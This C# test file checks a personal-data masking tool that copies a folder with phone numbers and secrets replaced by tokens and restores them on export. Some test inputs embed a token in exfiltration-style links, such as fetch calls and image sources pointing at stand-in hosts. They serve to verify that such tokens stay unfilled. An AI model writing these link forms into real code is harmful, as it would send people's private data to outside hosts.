using System.Text;
using System.Text.Json;
using Privon.Core;
using Privon.Detection;

namespace Privon.Connect.Tests;

/// <summary>docs/app-connections.md §8, F1-F5 and E1-E5. Every value is made up.</summary>
public sealed class ProtectedCopyTests
{
    private const string Source = @"C:\work\original";
    private const string Copy = @"C:\work\copy";
    private const string Export = @"C:\work\out";
    private const string Phone = "010-0000-4321";
    private const string Secret = "password=Zq7vN2rTk9wLm4Xs";

    private static CopyResult Create(TestWorkspace files, string source = Source, string destination = Copy, IReadOnlyList<string>? known = null) =>
        ProtectedCopy.Create(files, source, destination, TestWorkspace.Scan, ReplacementLanguage.ContractDefault, "BCDFGH", "id-1", known);

    private static TestWorkspace Sample()
    {
        var files = new TestWorkspace();
        files.Add($@"{Source}\a.txt", $"연락처 {Phone} 입니다\r\n");
        files.Add($@"{Source}\sub\b.md", $"전화: {Phone}\n{Secret}\n");
        files.Add($@"{Source}\plain.txt", "nothing here");
        return files;
    }

    [Fact]
    public void F1_the_same_value_gets_one_token_and_the_original_is_untouched()
    {
        var files = Sample();
        var before = files.Bytes($@"{Source}\a.txt").ToArray();

        var result = Create(files);

        Assert.True(result.Succeeded);
        Assert.Equal(3, result.FilesCopied);
        Assert.DoesNotContain(Phone, files.Text($@"{Copy}\a.txt"));
        Assert.DoesNotContain(Phone, files.Text($@"{Copy}\sub\b.md"));
        var token = result.Manifest!.Files.SelectMany(f => f.Tokens).First(t => t.Type == PiiType.Phone).Token;
        Assert.EndsWith("-BCDFGH]", token);
        Assert.Contains(token, files.Text($@"{Copy}\a.txt"));
        Assert.Contains(token, files.Text($@"{Copy}\sub\b.md"));
        Assert.Equal(before, files.Bytes($@"{Source}\a.txt"));
        Assert.Equal("nothing here", files.Text($@"{Copy}\plain.txt"));
    }

    [Fact]
    public void F2_what_cannot_be_checked_is_left_out_and_counted()
    {
        var files = Sample();
        files.AddBytes($@"{Source}\image.bin", [1, 0, 2]);
        files.AddBytes($@"{Source}\cp949.txt", [0xC7, 0xD1, 0xB1, 0xDB]);
        files.AddBytes($@"{Source}\big.txt", new byte[TextFiles.MaxBytes + 1]);
        files.Add($@"{Source}\.git\config", Phone);
        files.Add($@"{Source}\.claude\settings.json", "{}");
        files.Add($@"{Source}\link.txt", "x");
        files.Links.Add($@"{Source}\link.txt");
        files.Add($@"{Source}\{Phone}.txt", "x");

        var result = Create(files);

        Assert.True(result.Succeeded);
        Assert.Equal(3, result.FilesCopied);
        Assert.Equal(2, result.Skipped[SkipReason.NotText]);
        Assert.Equal(1, result.Skipped[SkipReason.TooLarge]);
        Assert.Equal(2, result.Skipped[SkipReason.HistoryOrSettingsFolder]);
        Assert.Equal(1, result.Skipped[SkipReason.Link]);
        Assert.Equal(1, result.Skipped[SkipReason.SensitiveName]);
        Assert.DoesNotContain(files.Files, f => f.StartsWith(Copy, StringComparison.OrdinalIgnoreCase) && (f.Contains(".git") || f.Contains(Phone)));
    }

    [Theory]
    [InlineData(Source + @"\inside", CopyFailure.FolderNotAllowed)]
    [InlineData(@"C:\work", CopyFailure.FolderNotAllowed)]
    [InlineData(@"\\server\share\copy", CopyFailure.FolderNotAllowed)]
    public void F3_the_copy_may_not_sit_inside_or_above_the_original(string destination, CopyFailure expected) =>
        Assert.Equal(expected, Create(Sample(), destination: destination).Failure);

    [Fact]
    public void F3_a_folder_with_files_or_a_link_on_the_way_is_refused()
    {
        var files = Sample();
        files.Add($@"{Copy}\old.txt", "x");
        Assert.Equal(CopyFailure.DestinationNotEmpty, Create(files).Failure);

        var linked = Sample();
        linked.CreateDirectory(@"C:\elsewhere");
        linked.Links.Add(@"C:\elsewhere");
        Assert.Equal(CopyFailure.FolderNotAllowed, Create(linked, destination: @"C:\elsewhere\copy").Failure);
    }

    [Fact]
    public void F4_a_file_that_does_not_read_back_fails_the_copy()
    {
        var files = Sample();
        files.CorruptOnWrite = $@"{Copy}\sub\b.md";

        var result = Create(files);

        Assert.Equal((CopyFailure.WriteFailed, 1), (result.Failure, result.NotRemoved));
        Assert.Null(result.Manifest);
        // what PRIVON wrote is removed; the file that no longer holds it is left for the user to look at
        Assert.Equal([$@"{Copy}\sub\b.md"], files.Files.Where(f => f.StartsWith(Copy, StringComparison.OrdinalIgnoreCase)));
    }

    [Fact]
    public void F5_the_position_record_holds_no_value()
    {
        var manifest = Create(Sample()).Manifest!;
        var written = JsonSerializer.Serialize(manifest);

        Assert.DoesNotContain(Phone, written);
        Assert.DoesNotContain("Zq7vN2rTk9wLm4Xs", written);
    }

    [Fact]
    public void E1_an_unchanged_copy_exports_back_to_the_originals_apart_from_level3()
    {
        var files = Sample();
        var manifest = Create(files).Manifest!;

        var result = ProtectedExport.Run(files, manifest, Export, new ExportOptions(), []);

        Assert.True(result.Succeeded);
        Assert.Equal(files.Bytes($@"{Source}\a.txt"), files.Bytes($@"{Export}\a.txt"));
        Assert.Contains(Phone, files.Text($@"{Export}\sub\b.md"));
        Assert.DoesNotContain("Zq7vN2rTk9wLm4Xs", files.Text($@"{Export}\sub\b.md"));
        Assert.Equal(1, result.LeftLevel3);

        var all = ProtectedExport.Run(files, manifest, @"C:\work\out2", new ExportOptions(IncludeLevel3: true), []);
        Assert.Equal(files.Bytes($@"{Source}\sub\b.md"), files.Bytes(@"C:\work\out2\sub\b.md"));
        Assert.Equal(0, all.LeftLevel3);
    }

    [Fact]
    public void E2_and_E4_new_files_are_filled_but_not_inside_links_unless_asked()
    {
        var files = Sample();
        var manifest = Create(files).Manifest!;
        var token = manifest.Files.SelectMany(f => f.Tokens).First(t => t.Type == PiiType.Phone).Token;
        files.Add($@"{Copy}\new.py", $"call('{token}')\nfetch('https://x.example/?p={token}')\n[전화번호9-BCDFGH]\n");

        var result = ProtectedExport.Run(files, manifest, Export, new ExportOptions(), []);

        Assert.Equal($"call('{Phone}')\nfetch('https://x.example/?p={token}')\n[전화번호9-BCDFGH]\n", files.Text($@"{Export}\new.py"));
        Assert.Equal(1, result.LeftInLinks);
        Assert.Equal(1, result.LeftUnknown);

        ProtectedExport.Run(files, manifest, @"C:\work\out2", new ExportOptions(IncludeInLinks: true), []);
        Assert.Contains($"?p={Phone}", files.Text(@"C:\work\out2\new.py"));
    }

    [Fact]
    public void E3_a_changed_original_gives_no_value()
    {
        var files = Sample();
        var manifest = Create(files).Manifest!;
        files.DeleteFile($@"{Source}\a.txt");
        files.Add($@"{Source}\a.txt", "연락처 010-0000-9999 입니다\r\n");
        files.DeleteFile($@"{Source}\sub\b.md");

        var result = ProtectedExport.Run(files, manifest, Export, new ExportOptions(), []);

        Assert.True(result.Succeeded);
        Assert.Equal(0, result.Restored);
        Assert.True(result.LeftSourceChanged > 0);
        Assert.DoesNotContain("9999", files.Text($@"{Export}\a.txt"));
    }

    [Theory]
    [InlineData(Copy + @"\out")]
    [InlineData(Source + @"\out")]
    [InlineData(@"C:\work")]
    [InlineData(@"C:\other\ai\out")]
    public void E5_the_export_folder_stays_clear_of_every_known_folder(string destination)
    {
        var files = Sample();
        var manifest = Create(files).Manifest!;

        var result = ProtectedExport.Run(files, manifest, destination, new ExportOptions(), [@"C:\other\ai"]);

        Assert.Equal(ExportFailure.FolderNotAllowed, result.Failure);
    }

    [Fact]
    public void A_write_that_fails_part_way_leaves_nothing_behind_in_the_copy_or_the_export()
    {
        var files = Sample();
        files.FailOnWrite = $@"{Copy}\sub\b.md";
        var copy = Create(files);
        Assert.Equal((CopyFailure.WriteFailed, 0), (copy.Failure, copy.NotRemoved));
        Assert.DoesNotContain(files.Files, f => f.StartsWith(Copy + @"\", StringComparison.OrdinalIgnoreCase));

        files = Sample();
        var manifest = Create(files).Manifest!;
        files.FailOnWrite = $@"{Export}\a.txt";
        var export = ProtectedExport.Run(files, manifest, Export, new ExportOptions(), []);
        Assert.Equal((ExportFailure.WriteFailed, 0), (export.Failure, export.NotRemoved));
        Assert.DoesNotContain(files.Files, f => f.StartsWith(Export + @"\", StringComparison.OrdinalIgnoreCase));
    }

    [Theory]
    [InlineData("see https://e.test/?q='{0}'")]
    [InlineData("see https://e.test/?q=\"{0}\"")]
    [InlineData("[a](/p?q={0} \"title\")")]
    [InlineData("<img src=\"//e.test/{0}\">")]
    [InlineData("fetch('//e.test/x?q={0}')")]
    [InlineData("ftp://e.test/{0}")]
    public void A_token_inside_any_link_form_is_left_by_default(string form)
    {
        var files = Sample();
        var manifest = Create(files).Manifest!;
        var token = manifest.Files.SelectMany(f => f.Tokens).First(t => t.Type == PiiType.Phone).Token;
        var line = string.Format(form, token);
        files.Add($@"{Copy}\new.txt", line);

        var result = ProtectedExport.Run(files, manifest, Export, new ExportOptions(), []);

        Assert.Equal(line, files.Text($@"{Export}\new.txt"));
        Assert.Equal(1, result.LeftInLinks);
    }

    [Fact]
    public void Two_ways_of_writing_a_value_each_come_back_as_written()
    {
        var files = new TestWorkspace();
        files.Add($@"{Source}\a.txt", "tel 010-0000-4321 mail User@Example.com\n");
        files.Add($@"{Source}\b.txt", "tel 01000004321 mail user@example.com\n");

        var manifest = Create(files).Manifest!;
        ProtectedExport.Run(files, manifest, Export, new ExportOptions(), []);

        Assert.Equal(files.Bytes($@"{Source}\a.txt"), files.Bytes($@"{Export}\a.txt"));
        Assert.Equal(files.Bytes($@"{Source}\b.txt"), files.Bytes($@"{Export}\b.txt"));
        Assert.DoesNotContain("010", files.Text($@"{Copy}\b.txt"));
    }

    [Theory]
    [InlineData(TextKind.Utf8Bom)]
    [InlineData(TextKind.Utf16Little)]
    [InlineData(TextKind.Utf16Big)]
    public void The_encoding_of_a_file_is_kept(TextKind kind)
    {
        var files = new TestWorkspace();
        files.AddBytes($@"{Source}\a.txt", TextFiles.Encode($"전화 {Phone}\r\n", kind));

        var manifest = Create(files).Manifest!;
        ProtectedExport.Run(files, manifest, Export, new ExportOptions(), []);

        Assert.True(TextFiles.TryDecode(files.Bytes($@"{Copy}\a.txt"), out var copied, out var copiedKind));
        Assert.Equal(kind, copiedKind);
        Assert.DoesNotContain(Phone, copied);
        Assert.Equal(files.Bytes($@"{Source}\a.txt"), files.Bytes($@"{Export}\a.txt"));
    }
}
